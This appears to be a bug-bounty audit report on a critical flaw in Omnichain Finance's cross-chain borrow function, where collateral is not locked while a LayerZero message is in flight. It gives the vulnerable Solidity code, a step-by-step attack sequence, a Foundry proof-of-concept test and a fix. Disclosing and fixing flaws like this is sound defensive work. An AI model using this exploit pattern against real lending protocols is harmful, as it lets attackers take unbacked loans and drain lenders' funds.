# [CRITICAL] Cross-Chain Stale Collateral Snapshot Enables Unbacked Borrows

## Metadata

| Field    | Value                        |
|----------|------------------------------|
| Protocol | Omnichain Finance            |
| Date     | 2026-06-13                   |
| Platform | Immunefi                     |
| Severity | Critical                     |
| Status   | Confirmed                    |
| Report   | N/A                          |

## Summary

When a user initiates a cross-chain borrow on Omnichain Finance, the source chain reads the user's collateral balance, encodes it into a LayerZero message payload, and sends it to the destination chain. The collateral is **not locked or escrowed** on the source chain during transit. The user can withdraw their collateral on the source chain while the LayerZero message is in flight, then receive borrowed assets on the destination chain backed by collateral that no longer exists.

## Vulnerability Detail

The cross-chain borrow flow has a critical time-of-check vs time-of-use (TOCTOU) vulnerability:

```solidity
// File: src/CrossChainRouter.sol#L142-L168
function borrowCrossChain(
    uint16 dstChainId,
    address borrowToken,
    uint256 borrowAmount
) external payable {
    // Step 1: Read collateral on source chain (snapshot)
    uint256 collateralValue = getAccountCollateral(msg.sender);
    
    // @audit collateral is NOT locked/escrowed here
    
    // Step 2: Validate borrow against collateral
    require(borrowAmount <= collateralValue * ltv / 1e18, "Undercollateralized");
    
    // Step 3: Encode snapshot into LZ payload
    bytes memory payload = abi.encode(
        msg.sender,
        borrowToken,
        borrowAmount,
        collateralValue  // @audit STALE — will be outdated by the time it arrives
    );
    
    // Step 4: Send cross-chain message (takes 1-10 minutes)
    ILayerZeroEndpoint(lzEndpoint).send{value: msg.value}(
        dstChainId, trustedRemote, payload, payable(msg.sender), address(0), bytes("")
    );
    
    // @audit User can now withdraw collateral on source chain!
}
```

**Attack sequence:**
1. Attacker deposits 100 ETH collateral on Chain A.
2. Attacker calls `borrowCrossChain()` to borrow 70 ETH worth of USDC on Chain B.
3. LZ message is in flight (1-10 min).
4. **Immediately** on Chain A: attacker calls `withdraw(100 ETH)` — succeeds because no lock.
5. LZ message arrives on Chain B: destination sees `collateralValue = 100 ETH` (stale snapshot).
6. Destination mints 70 ETH worth of USDC to attacker.
7. Result: attacker has 100 ETH + 70 ETH USDC, protocol has 0 collateral backing 70 ETH debt.

## Impact

- **Affected parties**: All lenders on the destination chain — their funds back the unbacked borrow.
- **Maximum loss**: Entire lending pool on destination chain. Attacker can repeat with multiple positions.
- **Likelihood**: High — requires only a standard wallet, no special tools. MEV bots will automate this.
- **Prerequisites**: LayerZero message latency > 1 block (always true in practice).

## Proof of Concept

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";

contract StaleCollateralExploit is Test {
    function test_unbacked_borrow() public {
        // 1. Attacker deposits 100 ETH on Chain A
        vm.prank(attacker);
        sourceRouter.deposit{value: 100 ether}();
        
        // 2. Initiate cross-chain borrow
        vm.prank(attacker);
        sourceRouter.borrowCrossChain{value: lzFee}(
            DST_CHAIN_ID, USDC, 70 ether
        );
        
        // 3. Immediately withdraw collateral (same block or next)
        vm.prank(attacker);
        sourceRouter.withdraw(100 ether); // @audit succeeds — no lock!
        
        // 4. Simulate LZ message delivery on destination
        vm.chainId(DST_CHAIN_ID);
        destRouter.lzReceive(/* stale payload with 100 ETH collateral */);
        
        // 5. Attacker now has:
        //    - 100 ETH (withdrawn from source)
        //    - 70 ETH worth of USDC (borrowed on destination)
        //    - 0 collateral backing the debt
        assertEq(attacker.balance, 100 ether);
        assertGt(IERC20(USDC).balanceOf(attacker), 0);
    }
}
```

## Recommendation

Lock collateral on the source chain before sending the cross-chain message:

```diff
  function borrowCrossChain(uint16 dstChainId, address borrowToken, uint256 borrowAmount) external payable {
      uint256 collateralValue = getAccountCollateral(msg.sender);
      require(borrowAmount <= collateralValue * ltv / 1e18, "Undercollateralized");
      
+     // Lock collateral until destination confirms or message expires
+     _lockCollateral(msg.sender, collateralValue);
+     pendingBorrows[msg.sender][nonce] = PendingBorrow({
+         amount: borrowAmount,
+         collateralLocked: collateralValue,
+         timestamp: block.timestamp,
+         status: Status.PENDING
+     });
      
      bytes memory payload = abi.encode(msg.sender, borrowToken, borrowAmount, collateralValue);
      ILayerZeroEndpoint(lzEndpoint).send{value: msg.value}(
          dstChainId, trustedRemote, payload, payable(msg.sender), address(0), bytes("")
      );
  }
```
